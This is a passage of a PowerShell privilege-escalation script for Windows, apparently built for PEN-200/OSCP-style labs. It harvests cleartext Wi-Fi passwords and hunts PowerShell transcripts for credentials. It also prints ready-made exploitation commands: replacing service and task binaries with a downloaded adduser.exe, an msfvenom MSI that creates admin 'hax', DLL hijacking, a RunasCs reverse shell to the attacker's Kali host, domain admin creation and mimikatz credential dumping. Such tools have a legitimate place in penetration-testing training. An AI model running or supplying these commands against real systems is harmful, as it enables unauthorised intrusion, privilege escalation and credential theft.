$wprof = netsh wlan show profiles 2>$null | Select-String 'All User Profile\s*:\s*(.+)$' | ForEach-Object { $_.Matches.Groups[1].Value.Trim() }
foreach($p in $wprof){
    $key = netsh wlan show profile name="$p" key=clear 2>$null | Select-String 'Key Content\s*:\s*(.+)$'
    if($key){ Vuln "MED" "Wi-Fi cleartext password" "SSID '$p' => $($key.Matches.Groups[1].Value.Trim())" "netsh wlan show profile name=`"$p`" key=clear" }
}
# PowerShell transcripts (files + policy)
$tpol = (Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription" 2>$null).EnableTranscripting
foreach($td in "C:\Users\Public\Transcripts","$env:USERPROFILE\Documents","C:\ProgramData\Microsoft\Windows\PowerShell\Transcripts"){
    Get-ChildItem $td -Include *transcript*.txt,*.txt -Recurse 2>$null | Where-Object { $_.Name -match 'transcript|powershell' } |
        Select-Object -First 5 | ForEach-Object { Vuln "MED" "PowerShell transcript found" "$($_.FullName)" "type `"$($_.FullName)`"  # may contain typed creds" }
}
if($tpol -eq 1){ Info "PS transcription policy ENABLED -> hunt transcript output dir for captured commands/creds" }
$sbl = (Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" 2>$null).EnableScriptBlockLogging
if($sbl -eq 1){ Info "ScriptBlockLogging ENABLED -> Get-WinEvent Microsoft-Windows-PowerShell/Operational (ID 4104) may hold typed code/creds" }
# internal listening ports (pivot / local-only service hint)
$lp = (Get-NetTCPConnection -State Listen 2>$null | Where-Object { $_.LocalAddress -in '127.0.0.1','::1' } | Select-Object -Expand LocalPort -Unique) -join ', '
if($lp){ Info "Local-only listening ports (pivot / local-service privesc candidates): $lp" }

# ---------------------------------------------------------------- 5. service exploitation
# Enumerate via the REGISTRY (works over WinRM/network-logon, unlike Get-CimInstance Win32_Service which
# returns nothing for a low-priv WinRM token - PEN-200 ch.17 caveat). Registry = robust everywhere.
Sec "5. Service misconfigurations"
Info "NOTE: adduser.exe (SharePoint) run as SYSTEM creates admin 'hax'/'P@ssw0rd123!' -> then ACCESS it via the END note below"
Get-ChildItem 'HKLM:\SYSTEM\CurrentControlSet\Services' -ErrorAction SilentlyContinue | ForEach-Object {
    $name = $_.PSChildName
    $ip = (Get-ItemProperty $_.PSPath -Name ImagePath -ErrorAction SilentlyContinue).ImagePath
    if(-not $ip){ return }
    $ip = [Environment]::ExpandEnvironmentVariables($ip.Trim())
    if($ip -match 'C:\\Windows\\' -or $ip -notmatch '\.exe'){ return }   # skip OS services
    # S2 unquoted path (space in path, no leading quote)
    if($ip -notmatch '^\s*"' -and $ip -match '\s.*\\.* '){
        Vuln "HIGH" "Unquoted service path: $name" "$ip" "place adduser.exe at the first writable space-break dir; Start-Service $name"
    }
    $bin = Clean-Path $ip
    # S1 writable binary
    $w = Get-Writable $bin
    if($w){
        # is it actually restartable? StartMode + SeShutdownPrivilege decide (auto+reboot-priv => you can trigger it)
        $sm = (Get-ItemProperty $_.PSPath -Name Start -EA 0).Start
        $smName = @{0='Boot';1='System';2='Automatic';3='Manual';4='Disabled'}[[int]$sm]
        $canReboot = ($priv -match 'SeShutdownPrivilege')
        $trig = if($smName -eq 'Automatic' -and $canReboot){"shutdown /r /t 0  (Auto + SeShutdown -> reboot restarts it as SYSTEM)"}elseif($smName -eq 'Manual'){"Start-Service $name (you can start it)"}else{"Restart-Service $name, else wait for reboot"}
        Vuln "HIGH" "Writable service binary: $name" "$w on $bin  [StartMode=$smName reboot-priv=$canReboot]" "move `"$bin`" bak; iwr http://$KaliIP/adduser.exe -Outfile `"$bin`"; then: $trig"
    }
    # S3 writable service registry key
    $rw = Get-Writable "HKLM:\SYSTEM\CurrentControlSet\Services\$name"
    if($rw){ Vuln "HIGH" "Writable service registry: $name" "$rw" "reg add HKLM\SYSTEM\CurrentControlSet\Services\$name /v ImagePath /d <payload> /f" }
}

# ---------------------------------------------------------------- 6. DLL hijack / writable PATH
Sec "6. DLL hijacking (writable %PATH% dirs)"
$env:Path -split ';' | Select-Object -Unique | ForEach-Object {
    $w = Get-Writable $_.Trim()
    if($w){ Vuln "HIGH" "Writable %PATH% dir (DLL hijack)" "$w on $_" "drop a malicious DLL named after one a privileged service loads" }
}
# 6b. DLL hijack via writable APPLICATION/SERVICE install dirs (ch.17.2.2 core vector - missing DLL)
Sec "6b. DLL hijack - writable app/service directories (missing-DLL)"
$appDirs = @()
Get-ChildItem 'HKLM:\SYSTEM\CurrentControlSet\Services' -ErrorAction SilentlyContinue | ForEach-Object {
    $ip = (Get-ItemProperty $_.PSPath -Name ImagePath -ErrorAction SilentlyContinue).ImagePath
    if($ip){ $b = Clean-Path ([Environment]::ExpandEnvironmentVariables($ip)); if($b -notmatch 'C:\\Windows\\'){ $appDirs += (Split-Path $b) } }
}
$appDirs += (Get-ChildItem 'C:\Program Files','C:\Program Files (x86)' -Directory -ErrorAction SilentlyContinue).FullName
$appDirs | Where-Object { $_ } | Select-Object -Unique | ForEach-Object {
    $w = Get-Writable $_
    if($w){ Vuln "HIGH" "Writable app dir (DLL hijack / missing-DLL): $_" "$w" "Procmon a copy -> find a 'NAME NOT FOUND' .dll it loads; compile a payload DLL of that name (x86_64-w64-mingw32-gcc p.c -shared -o <name>.dll) and drop it here; wait for the privileged app/service to run" }
}

# ---------------------------------------------------------------- 7. scheduled tasks
Sec "7. Scheduled tasks"
Get-ScheduledTask 2>$null | Where-Object { $_.State -ne 'Disabled' -and $_.Principal.UserId -notmatch "$env:USERNAME" } | ForEach-Object {
    $exe = $_.Actions.Execute
    if($exe){
        $exe2 = [Environment]::ExpandEnvironmentVariables($exe.Trim('"'))
        $w = Get-Writable $exe2
        if($w){
            $ti = $_ | Get-ScheduledTaskInfo 2>$null
            $when = if($ti){"NextRun=$($ti.NextRunTime) LastResult=$($ti.LastTaskResult)"}else{"schedule unknown"}
            Vuln "HIGH" "Writable scheduled-task binary: $($_.TaskName)" "runs as $($_.Principal.UserId); $w on $exe2 [$when]" "backup + replace `"$exe2`" with adduser.exe; wait for NextRun (needs a soon/recurring NextRunTime to be viable)" }
    }
}

# ---------------------------------------------------------------- 8. registry / autoruns
Sec "8. Registry & autoruns"
$aie1 = (Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer" 2>$null).AlwaysInstallElevated
$aie2 = (Get-ItemProperty "HKCU:\SOFTWARE\Policies\Microsoft\Windows\Installer" 2>$null).AlwaysInstallElevated
if($aie1 -eq 1 -and $aie2 -eq 1){
    Vuln "CRIT" "AlwaysInstallElevated (HKLM+HKCU = 1) -> any MSI runs as SYSTEM" "" `
      "msfvenom -p windows/x64/exec CMD='cmd /c net user hax P@ssw0rd123! /add & net localgroup administrators hax /add' -f msi -o e.msi; iwr http://$KaliIP/e.msi -Outfile e.msi; msiexec /quiet /qn /i e.msi   # then ACCESS hax - see END note"
}
foreach($rk in "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run","HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"){
    (Get-Item $rk 2>$null).Property | ForEach-Object {
        $v = (Get-ItemProperty $rk).$_; $b = Clean-Path $v; $w = Get-Writable $b
        if($w){ Vuln "HIGH" "Writable autorun binary ($_)" "$w on $b" "replace `"$b`" - runs at next privileged logon" }
    }
}
$sf = "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"
if((Get-Writable $sf)){ Vuln "MED" "Writable all-users Startup folder" "$sf" "drop a payload .exe/.lnk - runs at next admin logon" }

# ---------------------------------------------------------------- 9. kernel exploit hint
Sec "9. Kernel exploit hint"
Info "systeminfo -> save to Kali -> wesng:  python wes.py info.txt -c -i 'Elevation of Privilege'"
Info "few hotfixes ($hotfix) + old build ($($os.BuildNumber)) => check SeriousSAM/PrintNightmare/etc."

# ---------------------------------------------------------------- summary
Sec "PRIORITISED FINDINGS"
$order = @{CRIT=0;HIGH=1;MED=2;INFO=3}
$script:Findings | Sort-Object { $order[$_.Sev] } | ForEach-Object {
    $col = if($_.Sev -in 'CRIT','HIGH'){'Red'}elseif($_.Sev -eq 'MED'){'Yellow'}else{'Gray'}
    Write-Host ("  [{0}] {1}" -f $_.Sev, $_.Title) -ForegroundColor $col
    if($_.Exploit){ Write-Host "        -> $($_.Exploit)" -ForegroundColor DarkGreen }
}
# --- how to USE an admin user you created (many vectors above create 'hax') ---
Write-Host "`n=== IF YOU CREATED THE ADMIN USER 'hax' (P@ssw0rd123!) - HOW TO USE IT ===" -ForegroundColor Cyan
Write-Host "  confirm : net user hax   (should list 'Administrators' under Local Group Memberships)" -ForegroundColor Gray
Write-Host "  Kali WinRM(5985): evil-winrm -i $env:COMPUTERNAME -u hax -p 'P@ssw0rd123!'" -ForegroundColor Yellow
Write-Host "  Kali SMB  (445) : impacket-psexec 'hax:P@ssw0rd123!@<target-ip>'      # drops a SYSTEM shell" -ForegroundColor Yellow
Write-Host "  Kali RDP  (3389): xfreerdp /u:hax /p:'P@ssw0rd123!' /v:<target-ip> +clipboard /cert:ignore" -ForegroundColor Yellow
Write-Host "  LOCAL (no open port, this shell): iwr http://$KaliIP/RunasCs.exe -Outfile r.exe" -ForegroundColor Yellow
Write-Host "                                    .\r.exe hax 'P@ssw0rd123!' cmd.exe -r $KaliIP`:443   # catch: nc -lvnp 443" -ForegroundColor Yellow
Write-Host "  proof   : as hax ->  whoami /priv ; type C:\Users\Administrator\Desktop\proof.txt" -ForegroundColor Gray
Write-Host "  DOMAIN account? only if THIS box is the DC (SYSTEM on DC = domain control):" -ForegroundColor Gray
Write-Host "     on a DC:  net user hax P@ssw0rd123! /add /domain & net group `"Domain Admins`" hax /add /domain" -ForegroundColor DarkGray
Write-Host "     on a MEMBER: net user /domain FAILS as SYSTEM -> instead mimikatz sekurlsa::logonpasswords to steal a DOMAIN cred, pivot to DC" -ForegroundColor DarkGray
Write-Host "`n[+] done. Serve tools from Kali SharePoint (winPEAS/GodPotato/RunasCs/PowerUp/mimikatz) and pull with iwr/certutil." -ForegroundColor Green
Write-Host "[i] Cross-check with winPEAS, PowerUp Invoke-AllChecks, Seatbelt, or JAWS (serve from SharePoint)." -ForegroundColor Gray
